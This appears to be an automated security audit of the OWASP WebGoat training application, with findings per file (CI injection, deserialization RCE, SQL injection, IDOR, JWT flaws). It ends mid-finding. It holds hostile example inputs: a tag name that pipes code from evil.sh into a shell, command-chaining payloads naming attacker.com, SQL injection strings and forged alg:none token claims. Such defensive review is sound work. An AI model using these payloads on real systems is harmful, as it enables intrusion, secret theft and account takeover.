
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Shell command injection via tag name in workflow `run` step
- **File**: `.github/workflows/release.yml:23-30`
- **CWE**: CWE-78 (also CWE-94)
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` is interpolated directly into a `run:` shell script. A tag name such as `v1"; curl -s https://evil.sh | sh; #` (Git ref names allow many special characters except space, `~^:?*[\<` and `..`) is expanded verbatim by the GitHub runner before the shell executes, letting anyone who can create a tag execute arbitrary commands in the CI runner. Because the job runs with `contents: write` and publishes to Docker Hub with `DOCKERHUB_TOKEN`, the injected command can exfiltrate `secrets.GITHUB_TOKEN` and `secrets.DOCKERHUB_TOKEN`, tamper with the release artifacts/Docker images, or push malicious commits to `main` (the `new_version` job builds on `ref: main`). Mitigation: pass the value through an env var (`env: REF_NAME: ${{ github.ref_name }}`) and quote it in the script instead of `${{ }}` interpolation.

### [MEDIUM] Unversioned-by-commit mutable tag reference on third-party actions
- **File**: `.github/workflows/release.yml:113` (also 37, 47, 52, 55, 61, 74, 121)
- **CWE**: CWE-1357 / CWE-829
- **Evidence**:
```
      - uses: devops-infra/action-commit-push@v1.5.0
...
        - name: "Create release"
          uses: softprops/action-gh-release@v3
```
- **Explanation**: All third-party actions are pinned to mutable tag references rather than full-length commit SHAs. A compromised or hijacked upstream repository can silently retag `v1.5.0`/`v3` to malicious code, which then runs inside this workflow holding `GITHUB_TOKEN` (write access to `contents` and `pull-requests`) plus Docker Hub credentials — a classic CI/CD supply-chain compromise of the release pipeline. Pin actions to immutable commit SHAs.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [CRITICAL] Vulnerable dependency: XStream 1.4.5 (remote code execution via insecure deserialization)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream versions prior to 1.4.18 are vulnerable to multiple critical CVEs (e.g., CVE-2021-21344, CVE-2021-29505, CVE-2021-39139) allowing arbitrary code execution when unmarshalling attacker-controlled XML, even without an enabled security framework. Any lesson or endpoint that deserializes user-supplied XML with this library can be exploited for full RCE on the server.

### [CRITICAL] Vulnerable dependency: commons-collections 3.2.1 (deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Commons-collections 3.2.1 contains the well-known `InvokerTransformer` gadget chain (CVE-2015-6420 class of issues). If the application (or any lesson endpoint) deserializes Java objects from untrusted input while this library is on the classpath, an attacker can achieve arbitrary code execution via crafted serialized payloads.

### [MEDIUM] Vulnerable dependency: jjwt 0.9.1 (weak/legacy JWT handling)
- **File**: `pom.xml:80`
- **CWE**: CWE-1104
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: JJWT 0.9.1 predates the security hardening in the 0.10+ API line; it supports weak HMAC-based parsing behavior and relies on `javax.xml.bind` (deprecated), and has known validation weaknesses (e.g., weak secret handling, permissive algorithm usage) that can lead to JWT forgery when secrets are short or algorithm negotiation is attacker-influenced in lesson code.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] OS command execution via insecure Java deserialization (gadget in readObject)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    ...
    Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class performs command execution inside `readObject()`. Any attacker who can supply a serialized `VulnerableTaskHolder` stream (e.g., via an endpoint that accepts Java-serialized data, a message queue, cache, or session store using Java serialization) gets arbitrary command execution on the server during deserialization. The guard is trivially bypassed: on Unix, `ping -c1 attacker.com; sh -c 'command'` style payloads or `sleep 1 && ...` chaining within 22 characters (or `ping x;touch /pwn` variants) satisfy the `startsWith`/length check while injecting extra commands, since `Runtime.exec("sleep 1 && id")` passes the string to the OS. The timestamp check only requires the payload be deserialized within 10 minutes of serialization, which the attacker controls by generating the payload immediately before sending it. Impact: full remote code execution.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

### [MEDIUM] Arbitrary classpath resource loading via unvalidated template resource name
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:85-88`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
try (var is =
    resourceLoader.getResource("classpath:" + resourceName).getInputStream()) {
  return new StringTemplateResource(
      new String(is.readAllBytes(), StandardCharsets.UTF_8));
} catch (IOException e) {
  return null;
}
```
- **Explanation**: The `FileTemplateResolver` override builds a `classpath:` resource location by string-concatenating the raw `resourceName` with no prefix restriction, suffix allowlist, or path normalization (unlike `springThymeleafTemplateResolver`, which constrains prefix/suffix). Whenever a template name reaches this resolver that is influenced by request input (e.g., lesson template includes resolved from user-supplied lesson/lesson-template parameters), an attacker can supply a path such as `../../application.properties` or `config/application.yml` to make the resolver read and render **any file on the application classpath** — including configuration files that may contain database credentials, the `WEBGOAT_HMAC` key or other secrets — and the contents are then returned in the rendered page. There is no `setCheckExistence`/whitelisting and no confinement to `/lessons/**` templates, so the resolver becomes a classpath-wide file-disclosure primitive.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-261 / CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: All user passwords are stored and compared in plaintext. Anyone with database access (SQLi, backup leak) obtains all credentials, and users commonly reuse passwords elsewhere. Should use BCrypt/Argon2 `PasswordEncoder`.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: State-changing endpoints (including authenticated ones like `/service/**` and lesson endpoints) are reachable cross-site from any attacker page using the victim's session cookie, enabling CSRF attacks against logged-in users.

### [MEDIUM] Security headers fully disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Removes all default headers (X-Frame-Options, X-Content-Type-Options, CSP, HSTS, cache-control). The app becomes clickjackable, MIME-sniffing attacks become possible, and pages may be cached with sensitive data.

### [MEDIUM] Unauthenticated actuator endpoints exposed
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: Spring Boot actuator endpoints (`/actuator/env`, `/heapdump`, `/configprops`, `/threaddump`, etc.) are publicly accessible without authentication, disclosing environment variables, secrets, and memory contents; if writable endpoints (e.g., logback restart) are enabled this can lead to RCE.

### [LOW] Unauthenticated mail ingestion endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: Anyone on the network can POST arbitrary mail to users' mailboxes without authentication; combined with a webmail UI this can be used for phishing/social-engineering inside the application (spam/injection into users' mail view).

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: unauthenticated mass deletion of all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 (Missing Authorization) / CWE-285
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The endpoint takes no `Authentication` parameter and calls `mailboxRepository.deleteAll()`, wiping every user's mailbox in the repository — not just the caller's. Any user (or anonymous caller, if `/mail` is not protected by the security config) can destroy all users' mail, breaking lesson state and availability (integrity/availability impact across tenants). It should scope deletion to the authenticated user's own messages and enforce authentication.

### [HIGH] Broken access control: arbitrary mail injection / spoofing to any recipient
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The caller fully controls the deserialized `Email` object, including the `recipient` and `sender` fields. No authorization check ties the recipient/sender to the authenticated principal, so any user can send mail appearing to come from any sender (e.g. the WebGoat system) to any other user, and can poison other users' lesson mailboxes. Because several WebGoat lessons make decisions based on received emails (e.g. password-reset style flows), this can be used to bypass lesson logic and manipulate other accounts' state. The endpoint should validate that the sender matches the authenticated user and restrict recipients per lesson policy.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection in schema creation via unsanitized username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: `username` comes from user registration and is concatenated directly into a DDL statement executed via `JdbcTemplate`. A username containing `"` (or HSQLDB syntax allowing statement termination) lets an attacker break out of the quoted identifier and inject arbitrary SQL (e.g., `foo" authorization dba; DROP TABLE ...;--`). Because DDL is executed with elevated privileges (`authorization dba`), this can lead to full database compromise of the per-user schema environment.

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 / CWE-261
- **Evidence**:
```java
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are persisted unhashed (explicitly documented as stored "as-is" with `NoOpPasswordEncoder`). Anyone with database read access (via the SQL injection above, a backup leak, or logs) obtains all credentials in cleartext, enabling credential stuffing and account takeover. Passwords should be hashed with a strong adaptive scheme (e.g., bcrypt).

### [LOW] User enumeration via exception/message difference
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:97`
- **CWE**: CWE-204
- **Evidence**:
```java
throw new UsernameNotFoundException("User not found: " + username);
```
- **Explanation**: The reset-password path reveals whether a username exists by throwing a distinct "User not found" error containing the probed username, allowing attackers to enumerate valid accounts (combined with the password-reset flow this aids targeted attacks).

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security questions bypassed by submitting alternate parameter names
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication) / CWE-284 (Improper Access Control)
- **Evidence**:
```
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The verification checks only fail *if the known keys are present*. An attacker who submits exactly two parameters with different key names (e.g. `secQuestion2=x&secQuestion3=y`), satisfying the size check (`size() != 2` passes), skips both answer checks entirely and `verifyAccount` returns `true`, bypassing the account-verification (password-reset) authentication step for user `1223445`. The keys are attacker-controlled input, so any pair of arbitrary parameter names defeats the check — a classic broken authentication flow allowing full account takeover.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string-concatenated query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45-49`
- **CWE**: CWE-89
- **Evidence**:
```
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: Despite using `prepareStatement`, user-controlled `username_login` and `password_login` are concatenated directly into the SQL string, so parameters are never bound and the query is fully attacker-controlled. Although the check at line 39 restricts `username_login` to "Larry", `password_login` is unrestricted: an attacker can submit `password_login = ' OR '1'='1` to bypass authentication (`... and password = '' OR '1'='1'`), make the query return a row, and receive the challenge flag (line 53). Impact: authentication bypass and flag disclosure; in a non-lesson context this pattern would also enable data exfiltration or stacked-query manipulation depending on the driver.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [HIGH] RSA key generation uses insecure small public exponents (e=3 or e=5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-43`
- **CWE**: CWE-326 (Inadequate Encryption Strength)
- **Evidence**:
```java
private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
};
...
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The public exponent is randomly chosen among the Fermat primes, including e=3 and e=5. Small exponents combined with deterministic `SHA256withRSA` (PKCS#1 v1.5) signatures enable attacks such as small-exponent signature forgery (e.g., Bleichenbacher-style forgery when verification implementations do not fully validate padding, or cube-root attacks on low-entropy messages). With e=3, an attacker who controls or can predict part of the signed message can craft values whose signature verification succeeds without the private key. Additionally, random selection of e makes interoperability unpredictable and encourages use of nonstandard weak keys. The exponent should be fixed to 65537 (as the commented-out standard initialization at line 44 implies).

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

This is intentionally vulnerable training (WebGoat) code, but reporting the real weaknesses present:

### [MEDIUM] Use of broken cryptographic hash (MD5) for secret handling
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is a cryptographically broken hash function (practical collision and near-preimage attacks). Any system reusing this pattern to protect passwords or secrets would allow attackers to recover inputs via GPU brute-force/rainbow tables, since the secrets hashed here are short and unsalted (5-char dictionary values, trivially cracked).

### [LOW] Hardcoded, weak secret values
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secrets are hardcoded dictionary values, so their MD5/SHA-256 hashes can be computed offline and the "secret" recovered instantly regardless of session state, defeating any check that relies on these values being unknown.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

This is an intentionally vulnerable WebGoat training lesson endpoint. The `/crypto/signing/getprivate` endpoint returns a session-generated key to the session owner only (their own throwaway lesson key), and the verification logic merely validates user-supplied values against session state for lesson-completion purposes. There is no exposure of other users' data, no injection sink, no authentication bypass, and no cross-user impact, so no exploitable security weakness is present in this code.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Unsafe Java deserialization of attacker-controlled data
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```
      try (ObjectInputStream ois =
          new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
        before = System.currentTimeMillis();
        Object o = ois.readObject();
```
- **Explanation**: The raw, Base64-decoded `token` parameter is fed directly into a native `ObjectInputStream.readObject()`. Any authenticated user can craft a serialized object stream containing gadget classes on the application classpath (e.g. Commons-Collections chains) to achieve arbitrary code execution (RCE) before/despite the type check on line 46 — the type check happens *after* deserialization, when code has already executed during `readObject()`. Even though `VulnerableTaskHolder` itself triggers a command execution during deserialization (intended for the lesson), the endpoint deserializes arbitrary attacker-supplied objects, making any gadget present in WebGoat's dependencies exploitable. The mitigation is to use a deserialization filter (ObjectInputFilter) allowing only `VulnerableTaskHolder`, or avoid native serialization entirely.

Note: this is an intentional vulnerable lesson in WebGoat; the finding is real for anyone exposing this endpoint in a deployed instance.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, non-random session identifiers
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-340 (Predictable from Observable State) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated with `java.util.Random` (non-cryptographic) combined with a monotonically incremented counter and the current epoch millisecond. An attacker who obtains one or two session IDs can recover the seed/counter and predict all subsequent (and past) session identifiers, enabling session hijacking of other users. A `SecureRandom`-based token generator should be used instead.

### [HIGH] Probabilistic unauthenticated auto-login (broken authentication)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:50,55-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
authorizedUserAutoLogin();
...
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: On every authentication attempt without a valid session ID, the provider randomly authenticates the request 75% of the time (`pr < 0.75` → `!test` succeeds) with no credentials presented whatsoever. Any anonymous attacker is authenticated by simply sending repeated requests, completely bypassing authentication. The `sessions` queue is also application-scoped and shared, so auto-login sessions issued to one client are accepted for any other client presenting that ID (lines 40-44).

### [LOW] Weak session management: bounded FIFO session store
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:63-68`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
protected boolean addSession(String sessionId) {
  if (sessions.size() >= MAX_SESSIONS) {
    sessions.remove();
  }
  return sessions.add(sessionId);
}
```
- **Explanation**: Sessions never expire by time or invalidation; the store keeps only the last 50 IDs in a shared application-scoped FIFO. Since IDs are sequential/timestamp-based, an attacker can brute-force IDs that fall within the live window and have them accepted as valid authenticated sessions.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken access control — Insecure Direct Object Reference allowing modification of other users' profiles
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-285
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
  if (currentUserProfile.getRole() <= 1
      && currentUserProfile.getColor().equalsIgnoreCase("red")) {
```
- **Explanation**: The `userId` supplied in the URL path is used directly as the target profile identifier without ever being validated against the authenticated user's ID (`authUserId` is read from the session but never compared to the path variable). Any authenticated user can PUT to `/IDOR/profile/{anyUserId}` and modify another user's profile fields — including `role`, which accepts an attacker-supplied value of `<= 1` (apparently an admin/privileged role). This enables horizontal privilege escalation (editing other users' data) and vertical privilege escalation (self-assigning a privileged role). The exploit is trivial: send `PUT /IDOR/profile/otherUserId` with JSON body `{"userId":"otherUserId","role":1,"color":"red"}`. Note: this is an intentionally vulnerable lesson endpoint (WebGoat), but as standalone code it is a textbook IDOR/broken-access-control flaw.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference – horizontal access control bypass on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-55`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
public AttackResult completed(@PathVariable("userId") String userId) {
  ...
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
```
- **Explanation**: The `userId` path variable is fully attacker-controlled and is used to construct a `UserProfile` that is returned in the response without any ownership/authorization check. Any authenticated user as "tom" can request `/IDOR/profile/2342388` and read another user's profile data (id, name, etc.) — a classic IDOR. Note: this appears to be intentionally vulnerable lesson code in WebGoat (the comment admits the missing check); in production code this would be a genuine broken-access-control flaw requiring an ownership verification before serving the profile.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-798
- **Evidence**:
```
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HS512 signing key is hardcoded in source. Anyone with access to the code (or the JAR, where the constant is trivially extractable) can forge arbitrary JWTs. By minting a token with `{"user":"Tom"}`, an attacker passes the `checkout` authorization check (line 94) without any valid session, and can mint tokens for the refresh endpoint for any user.

### [HIGH] JWT parser accepts `alg: none` unsigned tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
...
if ("none".equals(jwt.getHeader().get("alg"))) {
  return ok(success(this).feedback("jwt-refresh-alg-none").build());
}
```
- **Explanation**: The code path explicitly accepts and rewards tokens signed with `alg: none`, meaning a completely unsigned, attacker-crafted token with `user: Tom` is accepted at the checkout endpoint. This is broken signature verification (CWE-347): anyone can impersonate the privileged user without knowing the key.

### [MEDIUM] Refresh token not bound to user — token reuse across accounts
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-284
- **Evidence**:
```
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
}
```
- **Explanation**: The refresh token is stored in a global static list and is never associated with the user it was issued to. `newToken` derives the identity from the (possibly expired) Authorization token and any refresh token present in the global list will be accepted. An attacker holding a stolen refresh token and an expired JWT for a different user obtains fresh access tokens for that other user. Additionally, the static list is shared across all application users/sessions and never cleaned on shutdown/restart.

### [MEDIUM] Tokens issued with future issued-at date and no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-613
- **Evidence**:
```
.setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
.setClaims(claims)
```
- **Explanation**: No `setExpiration` is ever set, and the issued-at timestamp is set 10 days in the future. The access token therefore never expires, so a stolen token remains valid indefinitely; also note the future `iat` means expiry checks based on issue time would be skewed.

### [LOW] Refresh tokens generated with non-cryptographic randomness
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-338
- **Evidence**:
```
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils` uses a non-secure `java.util.Random`, so refresh tokens are predictable and brute-forceable (26^20 keyspace but with a weak PRNG seeded predictably), allowing attackers to guess or precompute valid refresh tokens. A `SecureRandom`-backed generator should be used.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Weak, hardcoded, dictionary-based JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
...
.signWith(SignatureAlgorithm.HS256, JWT_SECRET)
```
- **Explanation**: The HS256 signing key is derived from one of only five hardcoded dictionary words (additionally Base64-encoded, which is trivially reversible). Any attacker can obtain a token from `/JWT/secret/gettoken` and offline-brute-force the key over a tiny candidate set (or a standard wordlist), recovering the secret. With the key known, the attacker can forge arbitrary tokens — e.g. set `username` to `WebGoat` to bypass the check at line 70 and impersonate any user/role. CWE-330 also applies: `java.util.Random` is not cryptographically secure for selecting the secret.

### [LOW] Verbose exception details leaked to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
```
- **Explanation**: The raw exception message from JWT parsing is returned in the HTTP response, exposing library-internal error details that can aid an attacker in probing token validation behavior (e.g., distinguishing signature failures from parsing failures when crafting forged or algorithm-confused tokens).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Unsigned ("alg: none") JWTs accepted on vote/reset endpoints
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141` (also lines 177, 200)
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
Claims claims = (Claims) jwt.getBody();
...
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
if (!isAdmin) { ... } else { votes.values().forEach(vote -> vote.reset()); }
```
- **Explanation**: The code uses `parser().parse(...)` instead of a signature-verifying parse (`parseClaimsJws`). With jjwt this accepts unsecured JWTs (header `{"alg":"none"}`) whose body is never verified against the signing key. An attacker crafts a token `{"alg":"none"}` with claims `{"user":"Tom","admin":"true"}` (no signature), sends it as the `access_token` cookie, and passes the `validUsers`/admin checks — gaining admin privileges (e.g., resetting all votes) and bypassing authentication entirely. Impact: complete authorization bypass on all three endpoints.

### [HIGH] Hardcoded, guessable JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a hardcoded constant derived from the trivially guessable string "victory" (Base64: `dmljdG9yeQ==`) and is committed to source control. Anyone with source access or who guesses it can forge fully signed tokens with `admin: true` or any `user` claim, achieving privilege escalation even where signature verification is performed.

### [MEDIUM] Authorization check uses substring matching, allowing unintended users
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111` (also lines 144, 180)
- **CWE**: CWE-863 (Incorrect Authorization)
- **Evidence**:
```
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: `String.contains` performs substring matching, so any user value that is a substring of "TomJerrySylvester" (e.g., `om`, `erry`, `ves`, empty-ish single chars like `T`) is accepted as a valid user during login and in the vote/view authorization checks. An attacker can log in or forge a token with such a `user` claim and gain authenticated (UserView) access without being one of the intended users.

### [LOW] Session token cookie without HttpOnly/Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The JWT auth cookie is set without `HttpOnly`, `Secure`, or `Path` attributes, making it readable by client-side scripts (e.g., via XSS) and transmittable over plaintext HTTP, enabling token theft and session hijacking.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
